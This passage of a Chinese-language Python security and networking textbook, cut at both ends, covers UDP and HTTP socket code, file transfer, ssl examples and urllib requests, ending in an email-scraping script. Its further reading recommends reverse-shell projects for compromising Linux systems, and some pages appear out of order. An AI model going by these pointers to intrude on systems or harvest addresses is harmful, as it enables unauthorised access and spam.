socket_server.close()
```

在前面的代码中，我们看到 `socket.SOCK_DGRAM` 创建了一个 UDP 套接字，指令 `data, addr = s.recvfrom(buffer)` 返回数据和源地址。

为了将套接字绑定到地址和端口号，我们使用 `bind()` 方法。由于我们不需要与客户端建立连接，因此我们不使用 `listen()` 和 `accept()` 方法来建立连接。我们可以直接开始与客户端通信。

要在 UDP 协议中接收消息，我们使用 `recvfrom()` 方法，该方法将要读取的字节数作为输入参数，并返回一个包含数据和接收数据的地址的元组。

要在 UDP 协议中发送消息，我们使用 `sendto()` 方法，该方法将数据作为第一个输入参数，并将包含主机名和端口号的元组作为要发送数据的套接字地址。

执行服务器脚本时，我们可以看到服务器正在监听的 IP 地址和端口，以及通信建立时从客户端收到的消息：

```
$ python udp_server.py
[*] Server UDP Listening on 127.0.0.1:6789
Message hello world received from ('127.0.0.1', 58669):
Response Hi linux
Message hello received from ('127.0.0.1', 58669):
Response Hi linux
```

## 实现 UDP 客户端

开始实现客户端时，我们需要声明服务器正在监听的 IP 地址和端口。这个端口号是任意的，但你必须确保使用与服务器相同的端口，并且没有使用已被另一个进程或应用程序占用的端口：

```python
SERVER_IP = "127.0.0.1"
SERVER_PORT = 6789
```

一旦建立了 IP 地址和端口的常量，就该创建套接字了，我们将通过它向服务器发送 UDP 消息：

```python
clientSocket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
```

最后，一旦我们构建了新的套接字，就该编写发送 UDP 消息的代码了：

```python
address = (SERVER_IP ,SERVER_PORT)
socket_client.sendto(bytes(message,encoding='utf8'),address)
```

你可以在 `udp_client_server` 文件夹内的 `udp_client.py` 文件中找到以下代码：

```python
import socket
SERVER_IP = "127.0.0.1"
SERVER_PORT = 6789
address = (SERVER_IP ,SERVER_PORT)
```

socket_client=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
while True:
    message = input("Enter your message > ")
    if message=="quit":
        break
    socket_client.sendto(bytes(message,encoding='utf8'),address)
    response_server,addr = socket_client.recvfrom(4096)
    print("Response from the server => %s" % response_server.decode())
socket_client.close()

在前面的代码中，我们创建了一个基于UDP协议的应用客户端。为了向特定地址发送消息，我们使用了`sendto()`方法；为了从服务器应用接收消息，我们使用了`recvfrom()`方法。

执行客户端脚本时，我们可以看到从服务器接收到的消息以及正在发送到服务器的消息：

```
$ python udp_client.py
Enter your message > hello world
Response from the server => I am the server accepting connections...
Enter your message > hello
Response from the server => Hi linux
Enter your message > quit
```

最后，需要考虑的是，如果我们尝试将`SOCK_STREAM`与UDP套接字一起使用，很可能会得到以下错误：

```
socket.error: [Errno 10057] A request to send or receive data was disallowed because the socket is not connected, and no address was supplied.
```

因此，重要的是要记住，在构建面向通过套接字传递消息的应用程序时，客户端和服务器需要使用相同的套接字类型。

## 在Python中实现HTTP服务器

了解了前面回顾的方法后，我们可以实现自己的HTTP服务器。对于这个任务，我们可以使用`bind()`方法，它接受IP地址和端口作为参数。

socket模块提供了`listen()`方法，它允许你将最多n个请求排队。例如，我们可以使用`mysocket.listen(5)`语句将最大请求数设置为5。

在下面的例子中，我们使用`localhost`来接受来自同一台机器的连接。端口可以是80，但由于需要root权限，我们将使用大于或等于8080的端口。你可以在`http_server`文件夹中的`http_server.py`文件中找到以下代码：

```
import socket
mySocket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
mySocket.bind(('localhost', 8080))
mySocket.listen(5)
while True:
    print('Waiting for connections')
    (recvSocket, address) = mySocket.accept()
    print('HTTP request received:')
    print(recvSocket.recv(1024))
    recvSocket.send(bytes("HTTP/1.1 200 OK\r\n\r\n <html><body><h1>Hello World!</h1></body></html> \r\n",'utf-8'))
    recvSocket.close()
```

这里，我们正在建立服务器的逻辑，每次它从客户端接收到请求时。我们使用`accept()`方法来接受连接，使用`recv()`方法读取传入数据，并使用`send()`方法向客户端响应一个HTML页面。

`send()`方法允许服务器向接受连接的套接字中定义的指定目标发送字节数据。这里的关键是服务器正在使用`accept()`方法在客户端侧等待连接。

## 测试HTTP服务器

如果我们想测试HTTP服务器，可以创建另一个脚本，让我们获取由我们创建的服务器发送的响应。你可以在`http_server`文件夹中的`testing_http_server.py`文件中找到以下代码：

```
import socket
webhost = 'localhost'
webport = 8080
print("Contacting %s on port %d ..." % (webhost, webport))
webclient = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
webclient.connect((webhost, webport))
webclient.send(bytes("GET / HTTP/1.1\r\nHost: localhost\r\n\r\n".
encode('utf-8')))
reply = webclient.recv(4096)
print("Response from %s:" % webhost)
print(reply.decode())
```

在运行前面的脚本后，当对在`localhost:8080`上创建的HTTP服务器发出请求时，你应该会收到以下输出：

```
Contacting localhost on port 8080 ...
Response from localhost:
HTTP/1.1 200 OK
<html><body><h1>Hello World!</h1></body></html>
```

在前面的输出中，我们可以看到`HTTP/1.1 200 OK`响应被返回给客户端。通过这种方式，我们正在测试服务器是否成功实现。

在本节中，我们回顾了如何使用TCP协议的客户端/服务器方法实现你自己的HTTP服务器。服务器应用是一个监听所有客户端连接并将响应发送给客户端的脚本。

## 通过套接字发送文件

以下示例的目标是实现一个客户端-服务器应用程序，允许在客户端和服务器之间发送文件。其思想是通过标准socket模块在两个Python程序之间建立客户端-服务器连接，并从客户端向服务器发送一个文件。

文件传输逻辑包含在两个函数中：客户端脚本定义了一个`send_file()`函数，用于通过套接字发送文件；服务器脚本定义了一个`receive_file()`函数，用于接收文件。此外，代码经过准备，可以发送任何格式和任何大小的文件。

你可以在`send_file_sockets`文件夹中的`send_file_client.py`文件中找到以下代码：

```
import os
import socket
import struct
def send_file(sock: socket.socket, filename):
    filesize = os.path.getsize(filename)
    sock.sendall(struct.pack("<Q", filesize))
    with open(filename, "rb") as f:
        while read_bytes := f.read(1024):
            sock.sendall(read_bytes)
with socket.create_connection(("localhost", 9999)) as connection:
    print("Connecting with the server...")
    print("Sending file...")
    send_file(connection, "send_file_client.py")
    print("File sended")
```

在客户端侧，`send_file()`方法提供以下任务：

- 1. 获取要发送的文件的大小。
- 2. 使用套接字对象的`send_all()`方法通知服务器将发送的字节数。
- 3. 使用`send_all()`方法以1024字节的块发送文件。

在服务器侧，`receive_file_size()`函数确保接收到表示要发送的文件大小的字节，这些字节由客户端通过`struct.pack()`编码，这是一个生成表示文件大小的字节序列的函数。你可以在`send_file_sockets`文件夹中的`send_file_server.py`文件中找到以下代码：

```
import socket
import struct
def receive_file_size(sock: socket.socket):
    fmt = "<Q"
    expected_bytes = struct.calcsize(fmt)
    received_bytes = 0
    stream = bytes()
    while received_bytes < expected_bytes:
        chunk = sock.recv(expected_bytes - received_bytes)
        stream += chunk
        received_bytes += len(chunk)
    filesize = struct.unpack(fmt, stream)[0]
    return filesize
```

在客户端侧，`receive_file()`函数方法提供以下任务：

- 1. 从套接字读取要从文件接收的字节数。
- 2. 打开一个新文件以保存接收到的数据。
- 3. 以1024字节的块接收文件数据，直到达到客户端报告的总字节数。

你可以在`send_file_sockets`文件夹中的`send_file_server.py`文件中找到以下代码：

```
def receive_file(sock: socket.socket, filename):
    filesize = receive_file_size(sock)
    with open(filename, "wb") as f:
        received_bytes = 0
        while received_bytes < filesize:
            chunk = sock.recv(1024)
            if chunk:
                f.write(chunk)
                received_bytes += len(chunk)

with socket.create_server(("localhost", 9999)) as server:
    print("Waiting the client connection on localhost:999 ...")
    connection, address = server.accept()
    print(f"{address[0]}:{address[1]} connected.")
    print("Receiving file...")
    receive_file(connection, "file_received.py")
    print("File received")
```

要测试你的代码，你需要确保修改对`send_file()`和`receive_file()`函数的调用，使用你想要发送的文件的路径和你想要接收它的文件的路径，在当前代码中，这个文件是名为`send_file_client.py`的文件，并以`file_received.py`的名称接收。首先，我们在一个终端中执行服务器脚本，在另一个终端中执行客户端脚本：

```
$ python send_file_server.py
Waiting the client connection on localhost:999 ...
127.0.0.1:48550 connected.
Receiving file...
File received
```

## 使用 TLS 和 SSL 模块实现安全套接字

标准 Python 库提供了 `ssl` 作为内置模块，可用作一个极简的 HTTP/HTTPS Web 服务器。它提供了对该协议的支持，并允许你通过子类化来扩展功能。此模块提供了对传输层安全加密的访问，并在底层使用 `openssl` 模块来管理证书。在文档中，你可以找到一些关于以安全方式建立连接和从服务器获取证书的示例。你可以在以下 URL 找到关于此模块的文档：https://docs.python.org/3/library/ssl.html。

接下来，我们将实现此模块提供的一些功能。例如，我们可以访问 `ssl` 模块支持的加密协议。你可以在 `ssl` 文件夹内的 `get_ciphers.py` 文件中找到以下代码：

```python
import ssl
ciphers = ssl.SSLContext(ssl.PROTOCOL_SSLv23).get_ciphers()
for cipher in ciphers:
    print(cipher['name'] + " " + cipher['protocol'])
```

在上面的代码中，我们使用 `get_ciphers()` 方法来获取密码协议以及获得的名称和版本：

```
$ python get_ciphers.py
TLS_AES_256_GCM_SHA384 TLSv1.3
TLS_CHACHA20_POLY1305_SHA256 TLSv1.3
TLS_AES_128_GCM_SHA256 TLSv1.3
ECDHE-ECDSA-AES256-GCM-SHA384 TLSv1.2
ECDHE-RSA-AES256-GCM-SHA384 TLSv1.2
ECDHE-ECDSA-AES128-GCM-SHA256 TLSv1.2
ECDHE-RSA-AES128-GCM-SHA256 TLSv1.2
ECDHE-ECDSA-CHACHA20-POLY1305 TLSv1.2
ECDHE-RSA-CHACHA20-POLY1305 TLSv1.2
ECDHE-ECDSA-AES256-SHA384 TLSv1.2
ECDHE-RSA-AES256-SHA384 TLSv1.2
ECDHE-ECDSA-AES128-SHA256 TLSv1.2
ECDHE-RSA-AES128-SHA256 TLSv1.2
DHE-RSA-AES256-GCM-SHA384 TLSv1.2
DHE-RSA-AES128-GCM-SHA256 TLSv1.2
DHE-RSA-AES256-SHA256 TLSv1.2
DHE-RSA-AES128-SHA256 TLSv1.2
```

我们可以实现的另一个功能是从特定域获取服务器证书。例如，我们可以从 `python.org` 域获取证书。你可以在 `ssl` 文件夹内的 `get_server_certificate.py` 文件中找到以下代码：

```python
import ssl
address = ('python.org', 443)
certificate = ssl.get_server_certificate(address)
print(certificate)
```

执行前面的脚本时，我们有可能生成一个包含证书信息的文件，并查看其生成的密钥：

```
$ python get_server_certificate.py >> server_certificate.crt
$ python get_server_certificate.py
-----BEGIN CERTIFICATE-----
MIIFKTCCBBGgAwIBAgISA+KJEyuCbf9DcYkoyEHvedfOMA0GCSqGSIb3DQEBCwUA
MDIxCzAJBgNVBAYTAlVTMRMwEQYDVQQKEwpMZXQncyBFbmNyeXB0MSMwIQYDVQQD
EwpMZXQncyBFbmNyeXB0MB4XDTE5MDcwNTE2MjEyM1oXDTIwMDcwNTE2MjEyM1ow
GjEYMBYGA1UEAxMPbWV0YS5sZXRzZW5jcnlwdDCCASIwDQYJKoZIhvcNAQEBBQAD
ggEPADCCAQoCggEBALgB
ZexqwwR/s0turNuQ+DhIX+Uzaii6LMRLitEwLO5DNIXhvMEE+efanQ/RadP9lMi
e6vSE3whskZRjL1mnUUwa2CChVA597+ZcLAyI+jG4tDJLl5LeJL3eyJMz0ekf67O
S3bivNkTv07ahnI3ErDb9tUOmoputlFrpi6X9yuRaiKgfcWF+2IrTRNowQqW16Hz
f7zikFksAFIMLj4V+WUJH/c1xhYjTI4S1bX4gLJWBAAQxYgjUD9tUCT5zhSCwvo5
ey/U7F5MgKHBhCwOlXZvpGIP3ZTBS9J+82tJRE0OKrua7oExZcYNJ/2MxgOLLNQw
43j+vp551FM0k3PcUtECAwEAAaOCAlIwggJOMA4GA1UdDwEB/wQEAwIFoDAdBgNV
HSUEFjAUBggrBgEFBQcDAQYIKwYBBQUHAwIwDAYDVR0TAQH/BAIwADAdBgNVHQ4E
FgQUj4how3pl2R79o6SM9Qnw0FIJyeswHwYDVR0jBBgwFoAUFC6zF7dYVsuuUA1A
5h+vnYsUwsVwQYIKwYBBQUHAQEESTBHMCECCsGAQUFBzABhhVodHRwOi8vcjMu
by5sZW5jci5vcmcwIgYIKwYBBQUHMAKGFmh0dHA6Ly9yMy5pLmxlbmNyLm9yZ8w
IwYDVR0RBwGoIMKi5wexXRob24ub3JnggpweXRob24ub3JnMwGA1UdIARFMEMw
CAYGZ4EMAQIBMDcGCysGAQQBgt8TAQEBMCgwJgYIKwYBBQUHAgEWGmh0dHA6Ly9j
aHMubGVuY3Iub3JnL3BzL3BvbGljeS9jcHMuaHRtbDBJBgNVHSAYMA0GCysGAQQB
JN+cTbp18jnFulJ0bF38Qs96nzXEnh0JgSXttJkAAAGDyEhzeAAABAMARjBEAiBK
xsLhJoB6sYpymgjQ+OnKurO4snED/qaGjyZ+3QmcJQIgXYEIp+3MxTFqQ3J/tsCf
cM6i/pY6UeCh2v3Ns6XtcPIAdgB6MoxU2LcttiDqOOBSHumEFnAyE4VNO9IrWpX
o1LrUgAAAYPISHOKAAAEAwBHMECIQC4XUm4zYrfbA4eLgUgN0+5bccYw/mJBHQY
4u+dxDWfpgIgUriJmuHMYtvTzYOQYPOeaflMzuqbEPKWujiIRuGGkwDQYJKoZI
hvcNAQELBQADggEBAKLEq+31TPcQi5PIwSh4kDTOPNskvW8SX/6n7grluT9mpHBb
WuhHNj+zzML8lFjzR+45Zm6KTKM+kY2XLHVz0MtEp2R5QD8KPmSIkOPgzgBXEELt
616PEDKPiP72oH1ty/ti0hXDBUOY8onUIkcRRbdMun1/LwgVznGUrwqOLKZPxg89
nGurrkySwO6ep2S9cXNtqlKZ60KTyL400k736sR1YNkvGbYUa/0wldF820/JupHi
kX6/2Fe14jXPrepbmYEP6u2LJso1/N0sPN57wThiKE+QXCUsykwIOXqhzyNCUmD8
JBicwHrPQz6nIG0m+zUAPRfygXjyDut/gDQV00k=
-----END CERTIFICATE-----
```

我们可以继续实现一个通过端口 443 安全连接到域的客户端。你可以在 `ssl` 文件夹内的 `socket_ssl.py` 文件中找到以下代码：

```python
import ssl
import socket
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
secure_socket = ssl.wrap_socket(sock)
data = bytearray()
try:
    secure_socket.connect(("www.google.com", 443))
    print(secure_socket.cipher())
    secure_socket.write(b"GET / HTTP/1.1 \r\n")
    secure_socket.write(b"Host: www.google.com\n\n")
    data = secure_socket.read()
    print(data.decode("utf-8"))
except Exception as exception:
    print("Exception: ", exception)
```

在前面的代码中，我们看到它如何通过套接字使用端口 443 连接并获取加密算法。同时，发出 GET 请求以读取服务器发送的响应头：

```
$ python socket_ssl.py
('TLS_AES_256_GCM_SHA384', 'TLSv1.3', 256)
HTTP/1.1 200 OK
Date: Thu, 10 Nov 2022 15:16:56 GMT
Expires: -1
Cache-Control: private, max-age=0
Content-Type: text/html; charset=ISO-8859-1
P3P: CP="This is not a P3P policy! See g.co/p3phelp for more info."
Server: gws
X-XSS-Protection: 0
X-Frame-Options: SAMEORIGIN
Set-Cookie: AEC=AakniG0uBW49Q_Qv3ZpQEO-OX_2tP2afModKwCwXrWtENcifbLSurT-5bg; expires=Tue, 09-May-2023 15:16:56 GMT; path=/; domain=.google.com; Secure; HttpOnly; SameSite=lax
Set-Cookie: __Secure-ENID=8.SE=ML8mFvchJl_JpkWwXwv8_QLS3du_BT0XQb0SYP4Z23ggPys7HAQIgleKv_cbxlIT8bcsDxpHTcN3V9p8k3G5ARGdXOie4D42MuOQwCqrSMc10txD0xG2v0iEZc-GyWckH1_b5Le02xIXxyxBurhMGy0e-G4HPUtIzxdeEJxrPp4; expires=Mon, 11-Dec-2023 07:35:14 GMT; path=/; domain=.google.com; Secure; HttpOnly; SameSite=lax
Set-Cookie: CONSENT=PENDING+459; expires=Sat, 09-Nov-2024 15:16:56 GMT; path=/; domain=.google.com; Secure
Alt-Svc: h3=":443"; ma=2592000,h3-29=":443"; ma=2592000,h3-Q050=":443"; ma=2592000,h3-Q046=":443"; ma=2592000,h3-Q043=":443"; ma=2592000,quic=":443"; ma=2592000
```

在前面脚本的执行中，我们可以看到加密算法和服务器发送的头信息。

我们可以继续实现一个带有安全套接字的服务器。对于这个任务，我们可以基于 `http.server` 模块的 `HTTPServer` 和 `BaseHTTPRequestHandler` 类实现一个接受 GET 请求的 HTTP 服务器作为基础。之后，我们需要使用为我们的域生成的证书来添加安全层。对于下面的示例，我们需要为 `HTTPServer` 脚本生成一个证书。对于证书的生成，我们可以使用像 OpenSSL 这样的工具，使用以下命令：

```
$ openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 365
Generating a RSA private key
................................................+++++
................................+++++
writing new private key to 'key.pem'
Enter PEM pass phrase:
Verifying - Enter PEM pass phrase:
-----
You are about to be asked to enter information that will be incorporated
into your certificate request.
What you are about to enter is what is called a Distinguished Name or a
DN.
There are quite a few fields but you can leave some blank
For some fields there will be a default value,
If you enter '.', the field will be left blank.
-----
Country Name (2 letter code) [AU]:
State or Province Name (full name) [Some-State]:
Locality Name (eg, city) []:
Organization Name (eg, company) [Internet Widgits Pty Ltd]:
Organizational Unit Name (eg, section) []:
Common Name (e.g. server FQDN or YOUR name) []:
Email Address []:
```

以下示例是一个简单的 HTTP 服务器，它向请求者响应 `Hello, world!`。请注意，`self.send_response(200)` 和 `self.end_headers()` 是向客户端请求发送响应和头信息的必需指令。你可以在 `ssl` 文件夹内的 `https_server.py` 文件中找到以下代码：

```python
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl
class SimpleHTTPRequestHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b'Hello, world!')
if __name__ == '__main__':
    https_server = HTTPServer(('localhost', 4443),
    SimpleHTTPRequestHandler)
```

## HTTP编程与Web认证

本章介绍用于发起请求和获取Web资源的urllib和requests模块。第三方requests模块是urllib模块的一个非常流行的替代方案；它拥有优雅的接口和强大的功能集，是简化HTTP工作流程的绝佳工具。此外，我们还将介绍HTTP认证机制以及如何使用requests模块来管理它们。最后，我们将介绍如何在Web应用程序中使用requests-oauthlib和jwt模块实现OAuth客户端和**JWT**令牌生成。

本章将为我们奠定基础，使我们熟悉Python中在需要使用提供不同功能的模块来向Web服务或REST API发起请求时的不同选择。

本章将涵盖以下主题：

- 使用urllib模块构建HTTP客户端
- 使用requests模块构建HTTP客户端
- Python中的认证机制
- 使用requests-oauthlib模块在Python中实现OAuth客户端
- 在Python中实现**JSON Web Tokens (JWTs)**

## 技术要求

为了充分利用本章内容，您需要了解Python编程的基础知识，并具备一些HTTP基础知识。

此外，您需要在本地机器上安装Python发行版。我们将使用Python 3.10版本，可从https://www.python.org/downloads下载。

本章的示例和源代码可在GitHub仓库https://github.com/PacktPublishing/Python-for-Security-and-Networking中找到。

请查看以下视频以查看实际代码：https://packt.link/Chapter04。

### 使用urllib.request构建HTTP客户端

urllib.request包是用于HTTP任务的推荐Python标准库包。urllib包具有简单的接口，并且能够管理与HTTP请求相关的所有任务。

### 介绍HTTP协议

HTTP是一种应用层协议，定义了客户端、代理和服务器在信息交换时需要遵循的规则。它由两个元素组成：

- 客户端向远程服务器上的特定资源发出的请求，该资源由URL指定
- 服务器发送的响应，提供客户端请求的资源

HTTP协议是一种无状态协议，不存储客户端和服务器之间交换的信息。由于它是在HTTP事务期间存储信息的无状态协议，因此需要借助其他技术来存储数据。最常见的方法是cookie（存储在客户端的值）或会话（服务器端为存储一个或多个HTTP事务信息而保留的临时内存空间）。

服务器返回一个HTTP代码，指示客户端请求的操作的结果。此外，请求可以使用头部在请求和响应中包含附加信息。

同样重要的是要注意，HTTP协议在底层使用套接字来建立客户端-服务器连接。在Python中，我们能够使用更高级别的模块，如urllib.request，它将我们从底层的套接字服务中抽象出来。

有了对HTTP协议的基本理解，我们现在将更进一步，使用不同的Python库构建HTTP客户端。

每次向Web服务器发出请求时，它都会接收并处理该请求，然后返回请求的资源以及HTTP头部。HTTP响应的状态码指示特定的HTTP请求是否已成功完成。

在上面的代码中，我们看到了SimpleHTTPRequestHandler类的实现，它继承自BaseHTTPRequestHandler类。该类有一个do_GET方法用于处理GET请求。在我们的主程序中，我们使用端口4443创建一个HTTP服务器，然后使用create_default_context()，我们为其添加带有证书的安全层。最后，我们使用上下文对象的wrap_socket()方法在创建的套接字上建立服务器。

```python
context = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
context.load_cert_chain(certfile="cert.pem", keyfile="key.pem")
https_server.socket = context.wrap_socket(https_server.socket, server_side=True)
https_server.serve_forever()
```

执行前面的脚本时，它首先要求输入PEM密码短语或我们用于创建证书的密码。如果密码正确，我们就可以在建立的端口4443上使用https安全地发出请求：

```
$ python https_server.py
Enter PEM pass phrase:
127.0.0.1 - - [10/Nov/2022 17:48:28] "GET / HTTP/1.1" 200 -
```

当使用浏览器在服务器上发出GET请求，例如https://localhost:4443时，它将调用do_GET()方法并返回消息Hello world。

## 总结

在本章中，我们回顾了使用socket模块在Python中实现基于TCP和UDP协议的客户端-服务器架构。首先，我们回顾了socket模块用于实现客户端以及从域名解析IP地址的主要方法，包括异常管理。我们继续实现了实际用例，例如端口扫描和使用TCP和UDP协议进行消息传递的客户端-服务器应用程序。最后，我们使用SSL套接字以安全的方式实现了我们自己的客户端-服务器应用程序。

套接字提供的主要优势是它们实时维护连接，我们可以从连接的一端发送和接收数据到另一端。例如，我们可以创建自己的聊天工具，即一个允许实时接收和发送消息的客户端-服务器应用程序。

在下一章中，我们将探索用于Python的HTTP请求包，通过REST API执行请求以及服务器中的认证。

## 问题

在结束之际，这里列出了一些问题，供您测试对本章材料的掌握程度。您可以在*附录*的*评估*部分找到答案：

1. socket模块的哪个方法允许服务器套接字接受来自另一个主机的客户端套接字的请求？
2. socket模块的哪些方法允许您从IP地址发送和接收数据？
3. socket模块的哪个方法允许您使用套接字实现端口扫描并检查端口状态？
4. TCP和UDP协议有什么区别，以及如何在Python中使用socket模块实现它们？
5. 我们可以使用哪个Python模块和主要类来创建HTTP服务器？

## 延伸阅读

在以下链接中，您可以找到有关所提及工具的更多信息以及socket模块的官方Python文档：

- **socket模块文档**：https://docs.python.org/3/library/socket.html
- **Python socket示例**：https://realpython.com/python-sockets
- **安全套接字连接**：https://docs.python.org/3/library/ssl.html
- **其他与获取反向shell相关的项目**：
  当执行渗透测试时，有时会发现关键漏洞，利用这些漏洞可以生成shell，该shell可以根据需要绑定或反向连接。为此，GitHub上有一个有趣的项目叫做**Shellerator**，它通过一个向导，教授可以针对目标执行的有效命令以生成shell。该项目使用Python 3开发，有一个名为requirements.txt的文件，可以使用PIP安装所有依赖项。另一个有趣的项目是https://github.com/0xTRAW/PwnLnX，它是一个用于入侵Linux系统的高级**多线程、多客户端** Python反向shell。

## 加入我们的Discord社区

加入我们社区的Discord空间，与作者和其他读者进行讨论：

https://packt.link/SecNet

![](img/94718076aff7986b25e38f5571b77c9e_140_0.png)

我们可以通过响应对象的 `status` 属性读取状态码。值 `200` 是一个 HTTP 状态码，表示请求已成功。

状态码分为以下几组：

- 100：信息性
- 200：成功
- 300：重定向
- 400：客户端错误
- 500：服务器错误

在 3XX 状态码类别中，我们可以找到 `302` 重定向码，它表示由 `location` 头给出的某个 URL 已被临时移动，直接指向新位置。另一个我们可以找到的代码是 `307`，当浏览器检测到 URL 使用 HTTPS 时，它被用作内部重定向。

在下一节中，我们将介绍 `urllib` 模块，它允许我们测试网站或 Web 服务的响应，并且是实现 HTTP 和 HTTPS 协议的 HTTP 客户端的一个不错选择。

## 介绍 urllib 模块

`urllib` 模块允许通过各种协议（HTTP、FTP 和 SFTP）访问发布在网络上的任何资源（网页、文件、目录、图像等）。要开始使用 Web 服务，我们必须导入以下模块：

```
>>> import urllib.request
>>> import urllib.parse
```

使用 `urlopen` 函数，会生成一个类似文件的对象，用于从 URL 读取。该对象具有 `read`、`readline`、`readlines` 和 `close` 等方法，这些方法与文件对象的工作方式类似，尽管我们使用的是抽象了底层套接字使用的包装方法。

> `urllib.request` 模块允许通过其地址访问发布在互联网上的资源。如果我们查看 Python 3 模块的文档 https://docs.python.org/3/library/urllib.request.html#module-urllib.request，我们将看到该类的所有函数。

`urlopen` 函数提供了一个可选的 `data` 参数，用于使用 POST 方法向 HTTP 地址发送信息，其中请求本身会发送参数。此参数是一个具有正确编码的字符串：

```
urllib.request.urlopen (url, data = None, [timeout,] *, cafile = None,
capath = None, cadefault = False, context = None)
```

在下面的脚本中，我们使用 `urlopen` 方法执行 POST 请求，将 `data` 参数作为字典使用。你可以在 `urllib.request` 文件夹内的 `urllib_post_request.py` 文件中找到以下代码：

```
import urllib.request
import urllib.parse
data_dictionary = {"id": "0123456789"}
data = urllib.parse.urlencode(data_dictionary)
data = data.encode('ascii')
with urllib.request.urlopen("http://httpbin.org/post", data) as response:
    print(response.read().decode('utf-8'))
```

在前面的代码中，我们使用 `data` 字典执行 POST 请求。我们对 `data` 字典使用 `encode` 方法，因为 POST 数据需要是字节格式。

使用 `urllib` 检索 URL 的内容是一个直接的过程。你可以打开 Python 解释器并执行以下指令：

```
>>> from urllib.request import urlopen
>>> response = urlopen('http://www.packtpub.com')
>>> response
<http.client.HTTPResponse object at 0x7fa3c53059b0>
>>> response.readline()
```

这里我们使用 `urllib.request.urlopen()` 方法发送请求并接收来自 `https://www.packtpub.com` 域名的资源响应——在这种情况下，是一个 HTML 页面。然后我们将使用响应对象的 `readline()` 方法打印出接收到的 HTML 的第一行。

`urlopen()` 方法还支持为请求指定超时时间，该时间表示请求的等待时间；也就是说，如果页面加载时间超过我们指定的时间，将会导致错误：

```
>>> print(urllib.request.urlopen("http://packtpub.com",timeout=30))
```

在前面的示例中，我们可以看到 `urlopen()` 方法返回一个 `http.client.HTTPResponse` 类的实例。响应对象向我们返回请求和响应数据的信息：

```
<http.client.HTTPResponse object at 0x03C4DC90>
```

如果我们得到 JSON 格式的响应，可以使用 Python 的 `json` 模块来处理 JSON 响应：

```
>>> import json
>>> response = urllib.request.urlopen(url,timeout=30)
>>> json_response = json.loads(response.read())
```

在下面的脚本中，我们向一个返回 JSON 格式数据的服务发出请求。你可以在 `urllib.request` 文件夹内的 `json_response.py` 文件中找到以下代码：

```
import urllib.request
import json
url= "http://httpbin.org/get"
with urllib.request.urlopen(url) as response_json:
    data_json= json.loads(response_json.read().decode("utf-8"))
    print(data_json)
```

在前面的代码中，我们使用了一个返回 JSON 文档的服务。为了读取这个文档，我们使用了 `json` 模块，它提供了 `loads()` 方法，该方法返回一个 JSON 响应的字典。在前面脚本的输出中，我们可以看到 JSON 响应返回了一个字典，其中每个头信息都是键值对格式：

```
{'args': {}, 'headers': {'Accept-Encoding': 'identity', 'Host': 'httpbin.org', 'User-Agent': 'Python-urllib/3.6', 'X-Amzn-Trace-Id': 'Root=1-5ee671c4-fe09f0a062f43fc0014d6fa0'}, 'origin': '185.255.105.40', 'url': 'http://httpbin.org/get'}
```

现在你已经了解了 `urllib.request` 模块的基础知识，让我们继续学习如何使用此模块自定义请求头。

## 获取请求和响应头

HTTP 请求有两个主要部分——头部和正文。头部是包含有关响应的特定元数据的信息行，并告诉客户端如何解释响应。使用此模块，我们可以测试头部是否能提供 Web 服务器信息。

HTTP 头部包含有关 HTTP 请求和用于执行请求的客户端的不同信息。例如，`User-Agent` 提供有关用于执行请求的浏览器和操作系统的信息。

以下脚本将通过响应对象的 `headers` 属性获取站点头部。为此任务，我们可以使用 `headers` 属性或 `getheaders()` 方法。`getheaders()` 方法以元组列表的形式返回头部，格式为（头部名称，头部值）。你可以在 `urllib.request` 文件夹内的 `get_headers_response_request.py` 文件中找到以下代码：

```
import urllib.request
from urllib.request import Request
def chrome_user_agent(domain, USER_AGENT):
    opener = urllib.request.build_opener()
    opener.addheaders = [('User-agent', USER_AGENT)]
    urllib.request.install_opener(opener)
    response = urllib.request.urlopen(domain)
    print("Response headers")
    print("---------------------")
    for header,value in response.getheaders():
        print(header + ":" + value)
    request = Request(domain)
    request.add_header('User-agent', USER_AGENT)
    print("\nRequest headers")
    print("---------------------")
    for header,value in request.header_items():
        print(header + ":" + value)
if __name__ == '__main__':
    domain = "http://python.org"
    USER_AGENT = 'Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.101 Mobile Safari/537.36'
    chrome_user_agent(domain, USER_AGENT)
```

在前面的脚本中，我们使用特定版本的 Chrome 浏览器自定义了 `User-agent` 头部。要更改 `User-agent`，有两种选择。第一种是使用 `opener` 对象的 `addheaders` 属性。第二种涉及在创建请求对象时使用 `Request` 对象的 `add_header()` 方法添加头部。执行前面的脚本时，我们从特定 URL 获取响应和请求头部：

```
$ python get_headers_response_request.py
Response headers
-----------------
Connection:close
Content-Length:50999
Server:nginx
Content-Type:text/html; charset=utf-8
X-Frame-Options:DENY
Via:1.1 vegur, 1.1 varnish, 1.1 varnish
Accept-Ranges:bytes
Date:Sun, 20 Nov 2022 17:58:43 GMT
Age:36
X-Served-By:cache-iad-kiad7000025-IAD, cache-mad22049-MAD
X-Cache:HIT, HIT
X-Cache-Hits:50, 1
X-Timer:S1668967123.451624,VS0,VE1
Vary:Cookie
Strict-Transport-Security:max-age=63072000; includeSubDomains
Request headers
-----------------
User-agent:Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.101 Mobile Safari/537.36
```

我们刚刚学习了如何在 `urllib.request` 包中使用头部来获取有关特定域名或 URL 的 Web 服务器信息。接下来，我们将学习如何使用此包从 URL 中提取电子邮件。

## 使用 urllib.request 从 URL 中提取电子邮件

在下面的脚本中，我们可以看到如何使用正则表达式（`re`）模块来查找请求返回内容中包含 `@` 的元素，从而提取电子邮件。你可以在 `urllib.request` 文件夹内的 `get_emails_url_request.py` 文件中找到以下代码：

```
import urllib.request
import re
USER_AGENT = 'Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.101 Mobile Safari/537.36'
url = input("Enter url:")
opener = urllib.request.build_opener()
